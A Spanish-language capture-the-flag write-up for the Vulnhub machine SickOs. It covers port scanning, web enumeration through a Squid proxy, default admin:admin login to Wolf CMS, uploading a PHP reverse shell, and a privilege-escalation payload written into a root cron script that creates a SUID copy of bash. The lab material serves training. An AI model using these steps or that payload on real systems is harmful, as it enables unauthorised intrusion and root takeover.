---
tags:
  - Writeup
  - Vulnhub
tipo: Writeup
plataforma: Vulnhub
creador: D4rk
dificultad: Media
so: Linux
estado: Completada
---

## Writeup
---
### Hosts discovery (descubrimiento de hosts)
![[Pasted image 20260407143319.png]]

---
### Enumeración
```bash
# Nmap 7.98 scan initiated Tue Apr  7 14:41:25 2026 as: /usr/lib/nmap/nmap -p 22,3128 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 192.168.0.102
Nmap scan report for SickOs (192.168.0.102)
Host is up, received arp-response (0.00032s latency).
Scanned at 2026-04-07 14:41:25 -04 for 16s

PORT     STATE SERVICE    REASON         VERSION
22/tcp   open  ssh        syn-ack ttl 64 OpenSSH 5.9p1 Debian 5ubuntu1.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 09:3d:29:a0:da:48:14:c1:65:14:1e:6a:6c:37:04:09 (DSA)
| ssh-dss AAAAB3NzaC1kc3MAAACBAKR+poGstzHCvhf21JYTBM0Re+PhqJGlFqE9qsz+rjYb79p5haL7mEO+jJbTrIcFeDxm67lJjpp706apAn63BKfhZUDridKzg3knjz1fHiTJm3Yd8J3Jr8nUleDZ39MHg4jFo5FDPQN+YoTPBbbqE31h+HEx2IqrNUMDOfZihX2lAAAAFQD5Ujm4NXkcZAZEy+V3eCjaq4hv0wAAAIEAmpSVtu17cgVRCQqATzTXHmRoVOqYxVT4mTaEIgIKE6Hn6WM2srB42Ax8JRhg1l4c1zoUzBm3EZ5dFz4TqlWAit3gCx3Bzky3FXcKyFJC+xG57oYzqdiKeK/Kn+GScobJ4UW5AGRK9b78vD+LuPXtC7+4Z3E8afIt3kZUdpsvzqIAAACAdjq2iy2jUqw4rOW822/pv6oV7LPJNMHBkgRnLngkG5xb1kGsTgh0dKUMP/80k0PwsURQDoMYZoEFEUSQZegfATlXHU9cGpfAs9WbwcKt17YRpsNzyLO/JfbXQAodLyq4y76YH5mWP1kfGJV8MOA6Uheakw/pStUUz99dKUaYK2E=
|   2048 84:63:e9:a8:8e:99:33:48:db:f6:d5:81:ab:f2:08:ec (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDWRg1aMTDTD6PxPYag2yJUjFg55y8LP2IqZ9XL9SyTAWEW2XNnpAQ65CBLSftJ50kEOgcA/fNMd78bGhA3BRCPFnw5H2yEfPJkeD3B4aRRbVs6+O1ijY5tn0AqwwREsvmiGhg/0IXUmYzW9IUbrl+FTxu4uq5HcalfLZzA3AK0u/dw3IIAHF1pu1QlcQetbnM6NYtLkj2VCxIY6jf1QYQE27Nb2VTuQeOhRjYlGKP1VoG4SwWKpOUhAID0EbuIntJohMQDsw8bt8FpVdC9qjpOo1xMP4/hV1ITFkwHGVGQk9DxHEao8FYVBzJVx7BXd11pjBprDVOPspIqcIh+jjvN
|   256 51:f6:eb:09:f6:b3:e6:91:ae:36:37:0c:c8:ee:34:27 (ECDSA)
|_ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBPQn5eQ9jexF8Kv1aXlRLWmeobjzRhQPhtGV1UV+gE7pHzLXmmU1EUWyg/aQwRoAk6dKNawxuiPUwKETfFL8ejI=
3128/tcp open  http-proxy syn-ack ttl 64 Squid http proxy 3.1.19
| http-open-proxy: Potentially OPEN proxy.
|_Methods supported: GET HEAD
|_http-title: ERROR: The requested URL could not be retrieved
|_http-server-header: squid/3.1.19
MAC Address: 08:00:27:04:15:2C (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Apr  7 14:41:41 2026 -- 1 IP address (1 host up) scanned in 16.41 seconds
```

| Vector | Servicio (Puerto)  | Estado  | Qué permite                                  | Qué intentar        | Notas |
| ------ | ------------------ | ------- | -------------------------------------------- | ------------------- | ----- |
| 1      | ssh (22)           | Abierto | Acceso con credenciales al sistema           | Buscar credenciales |       |
| 2      | squid proxy (3128) | Abierto | Función de proxy entre internet y el usuario |                     |       |
### Squid Proxy
Aqui tenemos un squid proxy el cual funciona de intermediario entre el usuario e internet, este funciona principalmente para protocolos http, por lo que probablemente este corriendo un servicio web que no podemos ver por el proxy
Podemos comprobar esto haciendo un `curl` usando el parametro `-x` para especificar un proxy
```bash
# Comando
❯ curl -x http://192.168.0.102:3128 192.168.0.102:80
```
```html
# Respuesta
<h1>
BLEHHH!!!
</h1>
```

Para poder navegar libremente podemos configurar un proxy en foxyproxy
![[Pasted image 20260407145727.png]]
![[Pasted image 20260407152156.png]]

### HTTP 
Ahora se abre un nuevo vector de ataque el cual debemos enumerar. Gobuster cuenta con una opción para setear un proxy y así poder enumerar directorios
```bash
❯ sudo gobuster dir -u 192.168.0.102 --proxy http://192.168.0.102:3128 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt -x php,html,txt,js -o gobus.txt

# Directorios encontrados
index                (Status: 200) [Size: 21]
index.php            (Status: 200) [Size: 21]
connect              (Status: 200) [Size: 109]
robots               (Status: 200) [Size: 45]
robots.txt           (Status: 200) [Size: 45]
```

![[Pasted image 20260407153431.png|connect]]

Parece que tenemos un gesto de contenido wolfcms. Wolf CMS es un sistema de gestión de contenidos (CMS) de código abierto, ligero y rápido, escrito en PHP, diseñado para crear y administrar sitios web de forma sencilla. 
![[Pasted image 20260407153341.png|robots.txt]]
![[Pasted image 20260407154850.png|pagina]]

Enumeración de directorios en el directorio `/wolfcms`
```bash
docs                 (Status: 301) [Size: 321] [--> http://192.168.0.102/wolfcms/docs/]
index.php            (Status: 200) [Size: 3975]
index                (Status: 200) [Size: 3975]
public               (Status: 301) [Size: 323] [--> http://192.168.0.102/wolfcms/public/]
config.php           (Status: 200) [Size: 0]
config               (Status: 200) [Size: 0]
favicon              (Status: 200) [Size: 894]
robots               (Status: 200) [Size: 0]
robots.txt           (Status: 200) [Size: 0]
wolf                 (Status: 301) [Size: 321] [--> http://192.168.0.102/wolfcms/wolf/]
composer             (Status: 200) [Size: 403]
```

Dentro de esos archivos lo unico interesante que encontre fue la carpeta `wolf` que enumere para buscar directorios
```bash
index                (Status: 200) [Size: 0]
index.html           (Status: 200) [Size: 0]
icons                (Status: 301) [Size: 327] [--> http://192.168.0.102/wolfcms/wolf/icons/]
admin                (Status: 301) [Size: 327] [--> http://192.168.0.102/wolfcms/wolf/admin/]
plugins              (Status: 301) [Size: 329] [--> http://192.168.0.102/wolfcms/wolf/plugins/]
app                  (Status: 301) [Size: 325] [--> http://192.168.0.102/wolfcms/wolf/app/]
utils                (Status: 200) [Size: 0]
utils.php            (Status: 200) [Size: 0]
Framework            (Status: 200) [Size: 0]
Framework.php        (Status: 200) [Size: 0]
helpers              (Status: 301) [Size: 329] [--> http://192.168.0.102/wolfcms/wolf/helpers/]
```

Luego de enumerar mucho volví al comienzo y me di cuenta que en la pagina principal en el apartado de articles me mostraba esta url `http://192.168.0.102/wolfcms/?articles.html`, así que decidí usar `ffuf` para poder hacer un `directory listing` mas preciso 
```bash
# Comando
❯ ffuf -u "http://192.168.0.102/wolfcms/?FUZZ" -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt -e .php,.html.txt -x http://192.168.0.102:3128

# Directorios 
articles                [Status: 200, Size: 3507, Words: 383, Lines: 106, Duration: 506ms]
0                       [Status: 200, Size: 3725, Words: 390, Lines: 114, Duration: 609ms]
admin                   [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 347ms]
Articles                [Status: 200, Size: 3507, Words: 383, Lines: 106, Duration: 606ms]
about-us                [Status: 200, Size: 3317, Words: 352, Lines: 103, Duration: 720ms]
```
El escaneo mostró un par de rutas pero la mas interesante aquí es admin el cual corresponde a un panel de login
![[Pasted image 20260408055746.png|Panel de login]]
En este caso las credenciales eran `admin:admin`


---
### Explotación
Ya en el panel de administración de wolfcms podemos subir archivos hacia `/wolfcms/public` así que subir una reverse shell, en especifico la php-reverse-shell.php [pentestmonkey](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php) 
El archivo se puede ver en `/wolfcms/public/Payload`
![[Pasted image 20260408060814.png]]

Y luego de ponerme en escucha abrí el archivo consiguiendo un shell en la maquina
![[Pasted image 20260408061118.png]]

---
### Post Explotación
En el directorio `/var/www/` había un archivo `connect.py` con permisos de escritura, esto me sonaba a tarea de cron, así que entre a ver si labia algo configurado
![[Pasted image 20260412172059.png]]
Como lo intuía, cada minuto se ejecuta con python el script 

---
### Escalada de privilegios
La escalada es facil ahora, solo es modificar el `connect.py` y cargarle un payload que nos de una shell como root
en este caso cargue este payload
```python
#!/usr/bin/python
import os; os.system("cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash")
```
Este payload copia `/bin/bash` hacia `/tmp` con el nombre `rootbash` y le da privilegios de SUID 

Ya solo queda ejecutarlo con el parametro `-p` para preservar los privilegios
![[Pasted image 20260412173221.png]]
